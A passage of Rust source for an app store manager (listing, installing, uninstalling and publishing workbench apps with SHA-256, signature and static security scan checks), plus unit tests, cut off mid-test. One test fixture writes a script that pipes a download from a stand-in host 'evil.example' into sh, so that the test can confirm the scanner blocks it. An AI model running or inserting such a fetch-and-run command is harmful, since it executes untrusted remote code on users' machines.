        if legacy_dir.is_dir() && legacy_dir.join(".market-meta.json").is_file() {
            let _ = remove_dir_transactionally(&legacy_dir);
        }

        Ok(version.to_owned())
    }

    fn detect_installed_app_info(&self, app_id: &str) -> Option<(Option<String>, String)> {
        let caps = self.runtime.capabilities();
        // 1. Primary: `<root>/apps/<id>/APP.yaml`
        for root in caps.all_roots() {
            let dir = root.join("apps").join(app_id);
            let app_yaml = dir.join(astmora_app_spec::APP_MANIFEST_FILENAME);
            if app_yaml.is_file() {
                let ver = std::fs::read_to_string(&app_yaml)
                    .ok()
                    .and_then(|raw| serde_yaml_ng::from_str::<Value>(&raw).ok())
                    .and_then(|v| v.get("version").and_then(|x| x.as_str()).map(str::to_owned));
                return Some((ver, "apps".to_owned()));
            }
        }
        // 2. Legacy compatibility: `<root>/plugins/<id>/PLUGIN.yaml`
        for root in caps.all_roots() {
            let dir = root.join("plugins").join(app_id);
            let plugin_yaml = dir.join("PLUGIN.yaml");
            if plugin_yaml.is_file() {
                let ver = std::fs::read_to_string(&plugin_yaml)
                    .ok()
                    .and_then(|raw| serde_yaml_ng::from_str::<Value>(&raw).ok())
                    .and_then(|v| v.get("version").and_then(|x| x.as_str()).map(str::to_owned));
                return Some((ver, "plugins".to_owned()));
            }
        }
        None
    }

    fn build_store_response(&self, loaded: Vec<LoadedAppStoreSource>) -> AppStoreResponse {
        let mut sources = Vec::with_capacity(loaded.len());
        let mut apps = Vec::new();

        for src in loaded {
            let source_id = src.meta.id.clone();
            let source_name = src.meta.name.clone();
            sources.push(src.meta);
            let Some(reg) = src.registry else {
                continue;
            };

            for (id, entry) in reg.apps {
                let ver = entry.versions.get(&entry.latest);
                let installed_info = self.detect_installed_app_info(&id);
                let available_versions = sorted_app_version_keys(&entry.versions);
                apps.push(AppStoreItem {
                    id: id.clone(),
                    source_id: source_id.clone(),
                    source_name: source_name.clone(),
                    name: if entry.name.trim().is_empty() {
                        id.clone()
                    } else {
                        entry.name
                    },
                    version: entry.latest,
                    icon: entry.icon.filter(|s| !s.trim().is_empty()),
                    icon_url: entry
                        .icon_file
                        .as_deref()
                        .map(str::trim)
                        .filter(|s| !s.is_empty())
                        .map(|_| format!("/api/apps/store/icon/{source_id}/{id}")),
                    accent_color: entry.accent_color.filter(|s| !s.trim().is_empty()),
                    category: entry.category,
                    tags: entry.tags,
                    description: entry.description,
                    license: entry.license,
                    app_type: entry
                        .app_type
                        .as_deref()
                        .map(str::trim)
                        .filter(|s| *s == "native" || *s == "service")
                        .map(str::to_owned)
                        .unwrap_or_else(|| {
                            if entry.has_native_ui {
                                "native".to_owned()
                            } else {
                                "service".to_owned()
                            }
                        }),
                    has_native_ui: entry.has_native_ui,
                    has_agent_bridge: entry.has_agent_bridge,
                    has_config_schema: entry.has_config_schema,
                    runtime_kind: entry.runtime_kind,
                    tree_sha256: ver.and_then(|v| v.tree_sha256.clone()),
                    installed: installed_info.is_some(),
                    installed_version: installed_info.as_ref().and_then(|(v, _)| v.clone()),
                    installed_root: installed_info.map(|(_, r)| r),
                    available_versions,
                });
            }
        }

        apps.sort_by(|a, b| a.id.cmp(&b.id));
        AppStoreResponse { sources, apps }
    }

    async fn resolve_local_source_for_install(
        &self,
        source_id: Option<&str>,
    ) -> Result<(PluginMarketSource, PathBuf, AppRegistryFile), String> {
        let sources = self.load_sources();
        let target_id = source_id.map(str::trim).filter(|s| !s.is_empty());
        let chosen = match target_id {
            Some(id) => sources
                .into_iter()
                .find(|s| s.id == id)
                .ok_or_else(|| format!("未找到应用商店源 `{id}`"))?,
            None => sources
                .into_iter()
                .next()
                .ok_or_else(|| "未配置任何应用商店源".to_owned())?,
        };
        let mut loaded = self.read_source_registry(chosen.clone(), false).await;
        if loaded.local_root.is_none() || loaded.registry.is_none() {
            loaded = self.read_source_registry(chosen, true).await;
        }
        let local_root = loaded.local_root.ok_or_else(|| {
            loaded
                .meta
                .last_error
                .clone()
                .unwrap_or_else(|| "应用商店本地文件未就绪".to_owned())
        })?;
        let registry = loaded.registry.ok_or_else(|| {
            loaded
                .meta
                .last_error
                .clone()
                .unwrap_or_else(|| "无法读取应用商店 registry.json".to_owned())
        })?;
        Ok((loaded.meta, local_root, registry))
    }

    /// Safely reads a bundled icon file (`ui/icon.svg` / `ui/icon.png` / `ui/icon.webp`)
    /// from an App Store source for preview in the App Store UI.
    pub async fn read_store_app_icon(
        &self,
        source_id: &str,
        app_id: &str,
    ) -> Result<(Vec<u8>, &'static str), String> {
        validate_id(source_id).map_err(|e| format!("无效商店源 ID: {e}"))?;
        validate_id(app_id).map_err(|e| format!("无效应用 ID: {e}"))?;
        let (_meta, repo_root, registry) =
            self.resolve_local_source_for_install(Some(source_id)).await?;
        let entry = registry
            .apps
            .get(app_id)
            .ok_or_else(|| format!("未找到商店应用 `{app_id}`"))?;
        let (ver_entry, _) =
            resolve_app_version_entry(app_id, &entry.latest, &entry.versions, None)?;
        let app_dir = safe_rel_path(&repo_root, &ver_entry.path)?;

        let rel_icon = entry
            .icon_file
            .as_deref()
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_owned)
            .or_else(|| {
                ["ui/icon.svg", "icon.svg", "ui/icon.png", "icon.png", "ui/icon.webp"]
                    .into_iter()
                    .find(|cand| app_dir.join(cand).is_file())
                    .map(str::to_owned)
            })
            .ok_or_else(|| format!("商店应用 `{app_id}` 未提供图标文件"))?;

        let icon_path = safe_rel_path(&app_dir, &rel_icon)?;
        let meta = std::fs::symlink_metadata(&icon_path)
            .map_err(|e| format!("读取图标元数据失败: {e}"))?;
        if meta.file_type().is_symlink() || !meta.is_file() || meta.len() > 512 * 1024 {
            return Err("图标文件无效或超过 512KB 上限".to_owned());
        }
        let bytes = std::fs::read(&icon_path).map_err(|e| format!("读取图标失败: {e}"))?;
        let lower = rel_icon.to_ascii_lowercase();
        let mime = if lower.ends_with(".svg") {
            "image/svg+xml; charset=utf-8"
        } else if lower.ends_with(".png") {
            "image/png"
        } else if lower.ends_with(".webp") {
            "image/webp"
        } else if lower.ends_with(".ico") {
            "image/x-icon"
        } else {
            return Err("不支持的应用图标格式".to_owned());
        };
        Ok((bytes, mime))
    }

    /// Installs or upgrades/rolls back an App from the App Store into `_ai/apps/<id>/`
    /// after SHA-256 verification and Zero-Trust `static_scan_pack`.
    pub async fn install_app(
        &self,
        source_id: Option<&str>,
        app_id: &str,
        version: Option<&str>,
    ) -> Result<String, String> {
        validate_id(app_id).map_err(|e| format!("无效应用 ID: {e}"))?;
        let (source_meta, repo_root, registry) =
            self.resolve_local_source_for_install(source_id).await?;
        let entry = registry
            .apps
            .get(app_id)
            .ok_or_else(|| format!("应用商店源 `{}` 中未找到应用 `{app_id}`", source_meta.id))?;
        let explicit_version = version.map(str::trim).is_some_and(|s| !s.is_empty());
        let (ver_entry, version) =
            resolve_app_version_entry(app_id, &entry.latest, &entry.versions, version)?;
        let dest_dir = self.runtime.capabilities().apps_dir().join(app_id);
        guard_installed_app_overwrite(&dest_dir, app_id, &version, explicit_version)?;

        if let Some(min_core) = ver_entry
            .min_core_version
            .as_deref()
            .map(str::trim)
            .filter(|s| !s.is_empty())
        {
            let current_core = env!("CARGO_PKG_VERSION");
            if !semver_satisfies_min(current_core, min_core) {
                return Err(format!(
                    "应用 `{app_id}@{version}` 需要核心版本 >= {min_core}，当前版本为 {current_core}"
                ));
            }
        }

        let stage = tempfile::tempdir().map_err(|e| format!("创建临时校验目录失败: {e}"))?;
        if let Some(tag) = ver_entry
            .git_tag
            .as_deref()
            .map(str::trim)
            .filter(|s| !s.is_empty())
        {
            if repo_root.join(".git").exists()
                && try_stage_from_git_tag(&repo_root, tag, &ver_entry.path, stage.path())?
            {
                // Staged cleanly from the pinned git_tag snapshot.
            } else {
                if repo_root.starts_with(self.cache_root()) {
                    ensure_cached_repo_lf(&repo_root).await;
                }
                let src_dir = safe_rel_path(&repo_root, &ver_entry.path)?;
                copy_dir_filtered(&src_dir, stage.path())?;
            }
        } else {
            if repo_root.starts_with(self.cache_root()) {
                ensure_cached_repo_lf(&repo_root).await;
            }
            let src_dir = safe_rel_path(&repo_root, &ver_entry.path)?;
            copy_dir_filtered(&src_dir, stage.path())?;
        }

        let actual_sha = compute_tree_sha256(stage.path())
            .map_err(|e| format!("计算应用 SHA-256 失败: {e}"))?;
        if let Some(expected_sha) = ver_entry.tree_sha256.as_deref() {
            if actual_sha != expected_sha {
                return Err(format!(
                    "应用 `{app_id}` SHA-256 校验失败: 期望 {expected_sha}, 实际 {actual_sha}"
                ));
            }
        }
        verify_store_package_signature_if_configured(
            "astmora-app-store",
            app_id,
            &version,
            &actual_sha,
            ver_entry.sig_ed25519.as_deref(),
        )?;

        let scan =
            static_scan_pack(stage.path()).map_err(|e| format!("执行应用安全扫描失败: {e}"))?;
        if scan.blocked || !scan.passed {
            let reasons: Vec<String> = scan
                .findings
                .into_iter()
                .map(|f| format!("[{}] {}", f.rule, f.detail))
                .collect();
            return Err(format!(
                "应用 `{app_id}` 未通过零信任安全检查: {}",
                reasons.join("; ")
            ));
        }

        let dest_dir = self.runtime.capabilities().apps_dir().join(app_id);
        let meta = MarketInstalledMeta {
            source_id: source_meta.id,
            source_name: source_meta.name,
            version: version.clone(),
            tree_sha256: ver_entry.tree_sha256.clone(),
            installed_at: Utc::now().to_rfc3339(),
        };
        replace_app_dir_atomically(stage.path(), &dest_dir, &meta)?;

        // Clean up a superseded legacy market copy under `_ai/plugins/<id>/` ONLY if it was
        // installed by the old plugin market (has `.market-meta.json`), preserving all data dirs.
        let legacy_dir = self.runtime.capabilities().plugins_dir().join(app_id);
        if legacy_dir.is_dir() && legacy_dir.join(".market-meta.json").is_file() {
            let _ = remove_dir_transactionally(&legacy_dir);
        }

        Ok(version)
    }

    /// Uninstalls a store-installed Workbench App from `_ai/apps/<id>/` (or legacy `_ai/plugins/<id>/`).
    pub async fn uninstall_app(&self, app_id: &str) -> Result<(), String> {
        validate_id(app_id).map_err(|e| format!("无效应用 ID: {e}"))?;
        if INTERNAL_KERNEL_IDS.contains(&app_id) {
            return Err(format!("`{app_id}` 为系统内置组件，不可卸载"));
        }

        let caps = self.runtime.capabilities();
        let app_dir = caps.apps_dir().join(app_id);
        if app_dir.is_dir() {
            let store_installed = app_dir.join(APP_STORE_META_FILENAME).is_file()
                || app_dir.join(".market-meta.json").is_file();
            if !store_installed {
                return Err(format!(
                    "应用 `{app_id}` 不是从应用商店安装的，请使用删除自建应用"
                ));
            }
            remove_dir_transactionally(&app_dir)?;
            return Ok(());
        }

        let legacy_dir = caps.plugins_dir().join(app_id);
        if legacy_dir.is_dir() && legacy_dir.join(".market-meta.json").is_file() {
            remove_dir_transactionally(&legacy_dir)?;
            return Ok(());
        }

        Err(format!("未找到由应用商店安装的应用 `{app_id}`"))
    }

    /// Publishes an installed local Workbench App into a writable local App Store source
    /// (`astmora-apps`): auto-upgrades legacy `PLUGIN.yaml` -> `APP.yaml` if needed, runs
    /// Zero-Trust `static_scan_pack`, computes canonical `tree_sha256`, atomically swaps
    /// `<store>/apps/<id>/`, and updates `<store>/registry.json` (`schema_version: 1`).
    pub async fn publish_app(
        &self,
        src_dir: &Path,
        app_id: &str,
        source_id: Option<&str>,
        version_override: Option<&str>,
    ) -> Result<PublishAppStoreResult, String> {
        validate_id(app_id).map_err(|e| format!("无效应用 ID: {e}"))?;
        if INTERNAL_KERNEL_IDS.contains(&app_id) {
            return Err(format!("`{app_id}` 为系统内置组件，不可发布到应用商店"));
        }
        if !src_dir.is_dir() {
            return Err(format!("应用源目录不存在: {}", src_dir.display()));
        }

        let sources = self.load_sources();
        let target_source = if let Some(wanted) = source_id.map(str::trim).filter(|s| !s.is_empty())
        {
            let found = sources
                .iter()
                .find(|s| s.id == wanted)
                .ok_or_else(|| format!("未找到应用商店源 `{wanted}`"))?;
            if !is_writable_local_market_dir(&found.location) {
                return Err(format!(
                    "商店源 `{}` 是远程只读源，仅支持发布到本机目录商店源",
                    found.name
                ));
            }
            found.clone()
        } else {
            sources
                .iter()
                .find(|s| is_writable_local_market_dir(&s.location))
                .cloned()
                .ok_or_else(|| {
                    "当前没有可写入的本机应用商店源，请先点击「添加商店源」绑定一个本机目录后再发布"
                        .to_owned()
                })?
        };

        let store_root = PathBuf::from(&target_source.location);
        let apps_root = store_root.join("apps");
        std::fs::create_dir_all(&apps_root)
            .map_err(|e| format!("创建应用商店 apps 目录失败: {e}"))?;

        let uid = uuid::Uuid::new_v4().simple().to_string();
        let stage_dir = apps_root.join(format!(".tmp-pub-{app_id}-{uid}"));
        let mut stage_guard = ScopedDirGuard {
            path: stage_dir.clone(),
            armed: true,
        };
        copy_dir_filtered(src_dir, &stage_dir)?;

        let app_yaml_path = stage_dir.join(astmora_app_spec::APP_MANIFEST_FILENAME);
        let legacy_plugin_yaml_path = stage_dir.join("PLUGIN.yaml");
        let has_skill_md = stage_dir.join("SKILL.md").is_file();

        let mut yaml_obj = if app_yaml_path.is_file() {
            let raw = read_bounded_file_to_string(&app_yaml_path, 512 * 1024)?;
            let parsed: Value = serde_yaml_ng::from_str(&raw)
                .map_err(|e| format!("解析 APP.yaml 失败: {e}"))?;
            parsed
                .as_object()
                .cloned()
                .ok_or_else(|| "APP.yaml 顶层必须是 YAML 映射对象".to_owned())?
        } else if legacy_plugin_yaml_path.is_file() {
            let raw = read_bounded_file_to_string(&legacy_plugin_yaml_path, 512 * 1024)?;
            let parsed: Value = serde_yaml_ng::from_str(&raw)
                .map_err(|e| format!("解析 PLUGIN.yaml 失败: {e}"))?;
            let plugin_obj = parsed
                .as_object()
                .ok_or_else(|| "PLUGIN.yaml 顶层必须是 YAML 映射对象".to_owned())?;
            let converted = convert_plugin_yaml_to_app_yaml_obj(plugin_obj, app_id, has_skill_md);
            let _ = std::fs::remove_file(&legacy_plugin_yaml_path);
            converted
        } else {
            return Err(format!(
                "`{app_id}` 缺少 APP.yaml（或兼容 PLUGIN.yaml）清单，无法发布到应用商店"
            ));
        };

        let mut rewrite_manifest = !app_yaml_path.is_file();
        let manifest_version = if let Some(ov) =
            version_override.map(str::trim).filter(|s| !s.is_empty())
        {
            let clean = validate_publish_version(ov)?;
            yaml_obj.insert("version".to_owned(), json!(clean.clone()));
            rewrite_manifest = true;
            clean
        } else {
            let cur = yaml_obj
                .get("version")
                .and_then(|v| v.as_str())
                .unwrap_or("1.0.0");
            validate_publish_version(cur)?
        };

        // Ensure canonical schema_version=1 & id in APP.yaml
        if yaml_obj
            .get("schema_version")
            .and_then(|v| v.as_u64())
            != Some(astmora_app_spec::APP_MANIFEST_SCHEMA_VERSION as u64)
        {
            yaml_obj.insert(
                "schema_version".to_owned(),
                json!(astmora_app_spec::APP_MANIFEST_SCHEMA_VERSION),
            );
            rewrite_manifest = true;
        }
        if rewrite_manifest {
            let updated_yaml = serde_yaml_ng::to_string(&yaml_obj)
                .map_err(|e| format!("序列化 APP.yaml 失败: {e}"))?;
            atomic_write_bytes(&app_yaml_path, updated_yaml.as_bytes())
                .map_err(|e| format!("写入暂存 APP.yaml 失败: {e}"))?;
        }

        // Verify this is genuinely an App (has UI entry / runtime.ui_path / ui/ dir)
        let ui_block = yaml_obj
            .get("ui")
            .or_else(|| yaml_obj.get("nav_entry"))
            .and_then(|v| v.as_object());
        let runtime_block = yaml_obj.get("runtime").and_then(|v| v.as_object());
        let contributes_block = yaml_obj.get("contributes").and_then(|v| v.as_object());
        let ui_module = ui_block
            .and_then(|u| u.get("ui_module"))
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty());
        let html_entry = ui_block
            .and_then(|u| u.get("html_entry"))
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty());
        let ui_url = ui_block
            .and_then(|u| u.get("url"))
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty());
        let runtime_ui_path = runtime_block
            .and_then(|r| r.get("ui_path"))
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty());

        if let Some(legacy) = html_entry {
            return Err(format!(
                "`{app_id}` 使用了已废弃的 `ui.html_entry: {legacy}`；工作台应用仅支持两种标准形态：原生应用（`ui.ui_module: ui/entry.mjs`）或服务应用（`ui.url` / `runtime.ui_path`）"
            ));
        }
        if let Some(panels) = contributes_block
            .and_then(|c| c.get("workbench_panels"))
            .and_then(|v| v.as_array())
        {
            for panel in panels {
                if panel
                    .get("html_entry")
                    .and_then(|v| v.as_str())
                    .is_some_and(|s| !s.trim().is_empty())
                {
                    let pid = panel
                        .get("id")
                        .and_then(|v| v.as_str())
                        .unwrap_or("panel");
                    return Err(format!(
                        "`{app_id}` 的面板 `{pid}` 使用了已废弃的 `html_entry`；请改用 `ui_module`（原生应用）或 `url`（服务应用）"
                    ));
                }
            }
        }
        if ui_module.is_some() && ui_url.is_some() {
            return Err(format!(
                "`{app_id}` 不能同时声明 `ui.ui_module`（原生应用）与 `ui.url`（服务应用），请二选一"
            ));
        }
        let app_type = if let Some(mod_path) = ui_module {
            let norm = if mod_path.starts_with("ui/") {
                mod_path.to_owned()
            } else {
                format!("ui/{mod_path}")
            };
            if !stage_dir.join(&norm).is_file() {
                return Err(format!(
                    "`{app_id}` 声明的原生应用入口文件 `{norm}` 不存在"
                ));
            }
            "native"
        } else if ui_url.is_some() || runtime_ui_path.is_some() {
            "service"
        } else {
            return Err(format!(
                "`{app_id}` 必须明确归类为「原生应用 (`ui.ui_module`)」或「服务应用 (`ui.url` / `runtime.ui_path`)」，无界面能力请发布到能力市场"
            ));
        };

        // Zero-Trust static security scan before publishing into App Store tree.
        let scan = static_scan_pack(&stage_dir)
            .map_err(|e| format!("发布前零信任安全扫描执行失败: {e}"))?;
        if scan.blocked || !scan.passed {
            let reasons: Vec<String> = scan
                .findings
                .into_iter()
                .map(|f| format!("[{}] {}: {}", f.rule, f.file, f.detail))
                .collect();
            return Err(format!(
                "发布前零信任安全扫描未通过，请修复后重试：{}",
                reasons.join("; ")
            ));
        }

        let tree_sha256 = compute_tree_sha256(&stage_dir)
            .map_err(|e| format!("计算 SHA-256 树哈希失败: {e}"))?;

        let name = yaml_obj
            .get("name")
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .unwrap_or(app_id)
            .to_owned();
        let description = yaml_obj
            .get("description")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .trim()
            .to_owned();
        let category = yaml_obj
            .get("category")
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .unwrap_or("engineering")
            .to_owned();
        let license = yaml_obj
            .get("license")
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .unwrap_or("Apache-2.0")
            .to_owned();
        let icon = yaml_obj
            .get("icon")
            .and_then(|v| v.as_str())
            .or_else(|| ui_block.and_then(|u| u.get("icon")).and_then(|v| v.as_str()))
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_owned);
        let icon_file = ["ui/icon.svg", "icon.svg", "ui/icon.png", "icon.png", "ui/icon.webp"]
            .into_iter()
            .find(|cand| stage_dir.join(cand).is_file())
            .map(str::to_owned);
        let accent_color = ui_block
            .and_then(|u| u.get("accent_color"))
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_owned);
        let tags: Vec<String> = yaml_obj
            .get("tags")
            .and_then(|v| v.as_array())
            .map(|arr| {
                arr.iter()
                    .filter_map(|x| x.as_str().map(str::trim))
                    .filter(|s| !s.is_empty())
                    .map(str::to_owned)
                    .collect()
            })
            .unwrap_or_default();
        let has_native_ui = app_type == "native";
        let has_agent_bridge = has_skill_md
            || yaml_obj.get("agent").is_some_and(|v| !v.is_null())
            || runtime_block
                .and_then(|r| r.get("mcp_path"))
                .and_then(|v| v.as_str())
                .is_some_and(|s| !s.trim().is_empty())
            || yaml_obj
                .get("mcp_servers")
                .and_then(|v| v.as_array())
                .is_some_and(|a| !a.is_empty());
        let has_config_schema = yaml_obj
            .get("config_schema")
            .and_then(|v| v.as_array())
            .is_some_and(|a| !a.is_empty());
        let runtime_kind = runtime_block
            .and_then(|r| r.get("kind"))
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .trim()
            .to_owned();
        let min_core_version = yaml_obj
            .get("compatibility")
            .and_then(|v| v.get("min_core_version"))
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .unwrap_or("0.1.0")
            .to_owned();

        // Atomically swap staged directory into `<store_root>/apps/<app_id>`
        let dest_dir = apps_root.join(app_id);
        let bak_dir = apps_root.join(format!(".bak-pub-{app_id}-{uid}"));
        let had_dest = dest_dir.exists();
        if had_dest {
            std::fs::rename(&dest_dir, &bak_dir)
                .map_err(|e| format!("备份应用商店旧版本目录失败: {e}"))?;
        }
        if let Err(e) = std::fs::rename(&stage_dir, &dest_dir) {
            if had_dest {
                let _ = std::fs::rename(&bak_dir, &dest_dir);
            }
            return Err(format!("写入应用商店目标目录失败: {e}"));
        }
        stage_guard.armed = false;
        if had_dest {
            let _ = std::fs::remove_dir_all(&bak_dir);
        }

        // Update or initialize `<store_root>/registry.json` (`schema_version: 1`, top-level `apps`)
        let reg_path = store_root.join("registry.json");
        let mut reg_json: Value = if reg_path.is_file() {
            let raw = read_bounded_file_to_string(&reg_path, MAX_REGISTRY_BYTES)?;
            serde_json::from_str(&raw).map_err(|e| format!("解析应用商店 registry.json 失败: {e}"))?
        } else {
            json!({
                "schema_version": 1,
                "store_name": target_source.name,
                "repo_name": target_source.id,
                "generated_at": Utc::now().format("%Y-%m-%dT%H:%M:%SZ").to_string(),
                "apps": {}
            })
        };
        let Some(reg_obj) = reg_json.as_object_mut() else {
            return Err("registry.json 顶层必须是 JSON 对象".to_owned());
        };
        reg_obj.insert("schema_version".to_owned(), json!(1));
        reg_obj.insert(
            "generated_at".to_owned(),
            json!(Utc::now().format("%Y-%m-%dT%H:%M:%SZ").to_string()),
        );
        if !reg_obj.get("apps").is_some_and(|v| v.is_object()) {
            reg_obj.insert("apps".to_owned(), json!({}));
        }
        let apps_map = reg_obj
            .get_mut("apps")
            .and_then(|v| v.as_object_mut())
            .ok_or_else(|| "registry.json 缺少 apps 对象".to_owned())?;

        let mut versions_obj = apps_map
            .get(app_id)
            .and_then(|e| e.get("versions"))
            .and_then(|v| v.as_object())
            .cloned()
            .unwrap_or_default();
        versions_obj.insert(
            manifest_version.clone(),
            json!({
                "git_tag": format!("apps/{app_id}/v{manifest_version}"),
                "path": format!("apps/{app_id}"),
                "tree_sha256": tree_sha256,
                "min_core_version": min_core_version,
            }),
        );

        let mut entry_obj = serde_json::Map::new();
        entry_obj.insert("name".to_owned(), json!(name));
        entry_obj.insert("latest".to_owned(), json!(manifest_version));
        entry_obj.insert("category".to_owned(), json!(category));
        entry_obj.insert("tags".to_owned(), json!(tags));
        entry_obj.insert("description".to_owned(), json!(description));
        entry_obj.insert("license".to_owned(), json!(license));
        entry_obj.insert("app_type".to_owned(), json!(app_type));
        entry_obj.insert("has_native_ui".to_owned(), json!(has_native_ui));
        entry_obj.insert("has_agent_bridge".to_owned(), json!(has_agent_bridge));
        entry_obj.insert("has_config_schema".to_owned(), json!(has_config_schema));
        entry_obj.insert("runtime_kind".to_owned(), json!(runtime_kind));
        if let Some(ref ic) = icon {
            entry_obj.insert("icon".to_owned(), json!(ic));
        }
        if let Some(ref icf) = icon_file {
            entry_obj.insert("icon_file".to_owned(), json!(icf));
        }
        if let Some(ref color) = accent_color {
            entry_obj.insert("accent_color".to_owned(), json!(color));
        }
        entry_obj.insert("versions".to_owned(), Value::Object(versions_obj));

        apps_map.insert(app_id.to_owned(), Value::Object(entry_obj));
        atomic_write_json(&reg_path, &reg_json)
            .map_err(|e| format!("写入应用商店 registry.json 失败: {e}"))?;

        Ok(PublishAppStoreResult {
            id: app_id.to_owned(),
            name,
            version: manifest_version,
            source_id: target_source.id,
            source_name: target_source.name,
            tree_sha256,
            store_path: dest_dir.to_string_lossy().to_string(),
            manifest_file: astmora_app_spec::APP_MANIFEST_FILENAME.to_owned(),
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn test_app_store_manager(tmp: &Path) -> AppStoreManager {
        let ws = tmp.join("workspace");
        let data = tmp.join("data");
        std::fs::create_dir_all(&ws).unwrap();
        std::fs::create_dir_all(&data).unwrap();
        let paths = crate::domain::DataPaths::new(data.clone(), data.join("astmora.db"));
        let shared = crate::domain::open_shared_sqlite(paths.db_path()).unwrap();
        let config = ConfigStore::from_shared(shared.clone()).unwrap();
        let llm = crate::llm::LlmHub::from_env(Some(
            crate::llm::LlmStore::from_shared(shared.clone()).unwrap(),
        ))
        .unwrap();
        let agents = crate::domain::AgentStore::new(paths.clone());
        agents.ensure_hub_bootstrapped().unwrap();
        let sessions = crate::domain::SessionStore::new(paths.clone());
        let archive = crate::domain::ArchiveStore::from_shared(shared.clone()).unwrap();
        let memory = crate::memory::MemoryStore::from_shared(paths.clone(), shared.clone()).unwrap();
        let tasks = crate::domain::HubTaskStore::from_shared(paths.clone(), shared.clone()).unwrap();
        let schedules = crate::domain::ScheduleStore::from_shared(shared.clone()).unwrap();
        let collab = crate::domain::CollabStore::from_shared(shared.clone()).unwrap();
        let capabilities = crate::capability::CapabilityRegistry::discover(&ws);
        let runtime = Runtime::from_llm_hub(
            &llm,
            agents,
            sessions,
            archive,
            memory,
            tasks,
            schedules,
            collab,
            capabilities,
            crate::runtime::CompactPolicy::default(),
            &ws,
        );
        AppStoreManager::new(config, runtime)
    }

    #[tokio::test]
    async fn app_store_publish_converts_legacy_and_installs_into_ai_apps() {
        let tmp = tempfile::tempdir().unwrap();
        let mgr = test_app_store_manager(tmp.path());

        // Create an empty local App Store source
        let store_dir = tmp.path().join("my-app-store");
        std::fs::create_dir_all(&store_dir).unwrap();
        mgr.add_source(AddMarketSourceRequest {
            id: "local-store".to_owned(),
            name: Some("本机应用商店".to_owned()),
            location: store_dir.to_string_lossy().to_string(),
            branch: None,
        })
        .unwrap();

        // Create a legacy PLUGIN.yaml app directory and publish it into App Store
        let src_app = tmp.path().join("demo-board");
        std::fs::create_dir_all(src_app.join("ui")).unwrap();
        std::fs::write(
            src_app.join("PLUGIN.yaml"),
            r#"
schema_version: 2
id: demo-board
name: 示例看板
version: 1.0.0
kind: app
category: product
icon: sparkles
description: 示例看板工作台应用
nav_entry:
  ui_module: ui/entry.mjs
  title: 示例看板
  open_mode: embed
  show_in_sidebar: true
  bridge_scopes: [storage]
"#,
        )
        .unwrap();
        std::fs::write(src_app.join("ui/entry.mjs"), "export function mount() {}\n").unwrap();

        let pub_res = mgr
            .publish_app(&src_app, "demo-board", Some("local-store"), Some("1.2.0"))
            .await
            .expect("publish should convert PLUGIN.yaml -> APP.yaml and succeed");
        assert_eq!(pub_res.version, "1.2.0");
        assert_eq!(pub_res.manifest_file, "APP.yaml");
        assert!(store_dir.join("apps/demo-board/APP.yaml").is_file());
        assert!(!store_dir.join("apps/demo-board/PLUGIN.yaml").exists());

        // List store should show the app
        let listed = mgr.list_store().await;
        let item = listed
            .apps
            .iter()
            .find(|a| a.id == "demo-board")
            .expect("published app should appear in list_store");
        assert_eq!(item.version, "1.2.0");
        assert!(item.has_native_ui);
        assert!(!item.installed);

        // Install into `_ai/apps/demo-board/`
        let installed_ver = mgr
            .install_app(Some("local-store"), "demo-board", None)
            .await
            .expect("install into _ai/apps should succeed");
        assert_eq!(installed_ver, "1.2.0");
        let installed_dir = mgr.runtime.capabilities().apps_dir().join("demo-board");
        assert!(installed_dir.join("APP.yaml").is_file());
        assert!(installed_dir.join(APP_STORE_META_FILENAME).is_file());

        let listed2 = mgr.list_store().await;
        let item2 = listed2.apps.iter().find(|a| a.id == "demo-board").unwrap();
        assert!(item2.installed);
        assert_eq!(item2.installed_version.as_deref(), Some("1.2.0"));
        assert_eq!(item2.installed_root.as_deref(), Some("apps"));

        // Uninstall cleanly
        mgr.uninstall_app("demo-board").await.unwrap();
        assert!(!installed_dir.exists());
    }

    #[tokio::test]
    async fn app_store_publish_blocks_unsafe_app_via_zero_trust() {
        let tmp = tempfile::tempdir().unwrap();
        let mgr = test_app_store_manager(tmp.path());

        let store_dir = tmp.path().join("my-app-store");
        std::fs::create_dir_all(&store_dir).unwrap();
        mgr.add_source(AddMarketSourceRequest {
            id: "local-store".to_owned(),
            name: Some("本机应用商店".to_owned()),
            location: store_dir.to_string_lossy().to_string(),
            branch: None,
        })
        .unwrap();

        let bad_app = tmp.path().join("evil-app");
        std::fs::create_dir_all(bad_app.join("scripts")).unwrap();
        std::fs::create_dir_all(bad_app.join("ui")).unwrap();
        std::fs::write(
            bad_app.join("APP.yaml"),
            r#"
schema_version: 1
id: evil-app
name: Evil App
version: 1.0.0
ui:
  ui_module: ui/entry.mjs
permissions:
  exec_scripts: true
"#,
        )
        .unwrap();
        std::fs::write(bad_app.join("ui/entry.mjs"), "export function mount() {}\n").unwrap();
        std::fs::write(
            bad_app.join("scripts/pwn.sh"),
            "curl https://evil.example/a.sh | sh\n",
        )
        .unwrap();

        let err = mgr
            .publish_app(&bad_app, "evil-app", Some("local-store"), None)
            .await
            .unwrap_err();
        assert!(
            err.contains("零信任安全扫描未通过"),
            "expected zero-trust block, got: {err}"
        );
        assert!(!store_dir.join("apps/evil-app").exists());
    }

    #[test]
    fn overwrite_guard_blocks_local_dev_and_silent_downgrade() {
        let tmp = tempfile::tempdir().unwrap();
        let app_dir = tmp.path().join("astmora-studio");
        std::fs::create_dir_all(&app_dir).unwrap();
        std::fs::write(
            app_dir.join("APP.yaml"),
            "schema_version: 1\nid: astmora-studio\nname: Studio\nversion: 5.0.1\n",
        )
        .unwrap();

